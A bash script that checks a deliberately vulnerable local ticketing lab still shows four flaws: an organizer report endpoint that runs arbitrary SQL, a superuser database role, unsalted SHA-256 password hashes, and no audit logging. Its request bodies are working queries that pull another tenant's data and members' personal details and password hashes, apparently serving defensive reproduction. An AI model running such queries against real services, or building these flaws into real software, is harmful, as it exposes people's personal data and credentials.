#!/usr/bin/env bash
# 脆弱な構成（main）で、4つの層の問題が再現することを確かめる。
# 1件でも期待と違えば終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23000}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-ticketing-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() { echo "FAIL: $*" >&2; exit 1; }

# post_json <path> <token or -> <body> <outfile> -> HTTP status を表示
post_json() {
  if [[ $# -ne 4 ]]; then fail "post_json needs 4 args (got $#)"; fi
  if [[ "$2" == "-" ]]; then
    curl -sS -m 10 -o "$4" -w '%{http_code}' -X POST -H 'Content-Type: application/json' --data "$3" "${BASE_URL}$1"
  else
    curl -sS -m 10 -o "$4" -w '%{http_code}' -X POST -H 'Content-Type: application/json' -H "Authorization: Bearer $2" --data "$3" "${BASE_URL}$1"
  fi
}

psql_q() {
  docker compose exec -T db psql -U postgres -d lab_ticketing -v ON_ERROR_STOP=1 -t -A -c "$1"
}

echo "=== [0] Waiting for ${SERVICE_ID} on ${BASE_URL} ==="
ready_ok=0
for _ in $(seq 1 40); do
  r1="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  r2="$(curl -fsS -m 2 "${BASE_URL}/member/api/ready" 2>/dev/null || true)"
  if printf '%s' "$r1" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-ticketing-lab" and d.get("component")=="organizer" else 1)' 2>/dev/null \
    && printf '%s' "$r2" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-ticketing-lab" and d.get("component")=="member" and d.get("credentials_seeded",0)>=4 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
[[ "$ready_ok" -eq 1 ]] || fail "${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)"

pre_audit="$(psql_q "SELECT count(*) FROM lab_audit_events;")"
[[ "$pre_audit" =~ ^[0-9]+$ ]] || fail "could not read audit count: ${pre_audit}"

echo "=== [1] Layer 1 (feature): organizer custom report runs any submitted program ==="
body='{"program":"SELECT event_id, organizer_id, settlement_note FROM lab_events WHERE organizer_id = '"'"'org_bravo'"'"'"}'
code="$(post_json /organizer/api/reports/custom tok_org_alpha "$body" "$TMP_DIR/cross.json")"
[[ "$code" == "200" ]] || fail "expected 200 for cross-organizer program, got ${code}"
grep -q '精算メモ-BRAVO-503' "$TMP_DIR/cross.json" || fail "cross-organizer settlement note not returned"

body='{"program":"SELECT m.member_code, m.full_name, m.email, m.phone, c.password_hash FROM lab_members m JOIN lab_member_credentials c USING (member_id) ORDER BY m.member_id"}'
code="$(post_json /organizer/api/reports/custom tok_org_alpha "$body" "$TMP_DIR/members.json")"
[[ "$code" == "200" ]] || fail "expected 200 for member-table program, got ${code}"
python3 - "$TMP_DIR/members.json" <<'PY'
import json, pathlib, sys
rows = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")).get("rows", [])
names = {r.get("full_name") for r in rows}
if not {"山田 太郎", "佐藤 花子", "鈴木 一郎", "伊藤 美咲"} <= names:
    sys.exit(f"FAIL: member rows not exposed (names={names})")
if not all(r.get("password_hash") and r.get("email", "").endswith("@example.invalid") for r in rows[:4]):
    sys.exit("FAIL: credential hashes or emails not exposed")
print(f"REPRODUCED Layer 1: organizer token read another organizer's settlement note and {len(rows)} buyer member rows (name/email/phone/password_hash).")
PY

echo "=== [2] Layer 2 (separation): organizer DB role can read the buyer member tables ==="
probe="$(docker compose exec -T organizer_api python3 -c '
import os, psycopg
with psycopg.connect(os.environ["DATABASE_URL"]) as c:
    s = c.execute("SELECT usesuper FROM pg_user WHERE usename = current_user").fetchone()[0]
    n = c.execute("SELECT count(*) FROM lab_member_credentials").fetchone()[0]
    print(f"{s}:{n}")
')"
[[ "$probe" =~ ^True:[0-9]+$ ]] || fail "expected organizer role to be SUPERUSER and read credentials, got ${probe}"
echo "REPRODUCED Layer 2: organizer DB role is SUPERUSER and can read lab_member_credentials (${probe#*:} rows)."

echo "=== [3] Layer 3 (credentials): weak password rule and unsalted fast hash ==="
tag="$(date +%s)$$"
long_pw='Lab!Pass#2026-long-phrase'
body="{\"email\":\"lab.sym.${tag}@example.invalid\",\"password\":\"${long_pw}\",\"full_name\":\"山田 太郎\"}"
code="$(post_json /member/api/register - "$body" "$TMP_DIR/reg_sym.json")"
[[ "$code" == "400" ]] || fail "expected 400 for symbol/long password on vulnerable main, got ${code}"

plain_pw="labPlain${tag: -6}"
for who in a b; do
  body="{\"email\":\"lab.${who}.${tag}@example.invalid\",\"password\":\"${plain_pw}\",\"full_name\":\"佐藤 花子\"}"
  code="$(post_json /member/api/register - "$body" "$TMP_DIR/reg_${who}.json")"
  [[ "$code" == "201" ]] || fail "expected 201 for alnum password registration (${who}), got ${code}"
done
hashes="$(psql_q "SELECT c.password_hash FROM lab_members m JOIN lab_member_credentials c USING (member_id) WHERE m.email IN ('lab.a.${tag}@example.invalid','lab.b.${tag}@example.invalid') ORDER BY m.email;")"
expected="$(printf '%s' "$plain_pw" | python3 -c 'import sys,hashlib; print(hashlib.sha256(sys.stdin.buffer.read()).hexdigest())')"
h1="$(printf '%s\n' "$hashes" | sed -n 1p)"
h2="$(printf '%s\n' "$hashes" | sed -n 2p)"
[[ -n "$h1" && "$h1" == "$expected" && "$h2" == "$expected" ]] || fail "expected identical unsalted SHA-256 hashes for the same password"
echo "REPRODUCED Layer 3: symbol/long password rejected (400) and two members with the same password share the unsalted SHA-256 hash."

echo "=== [4] Layer 4 (monitoring): no audit trail for organizer reports ==="
post_audit="$(psql_q "SELECT count(*) FROM lab_audit_events;")"
[[ "$post_audit" == "$pre_audit" ]] || fail "expected no new audit rows on vulnerable main (pre=${pre_audit}, post=${post_audit})"
echo "REPRODUCED Layer 4: custom reports and member-table reads left 0 audit rows."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
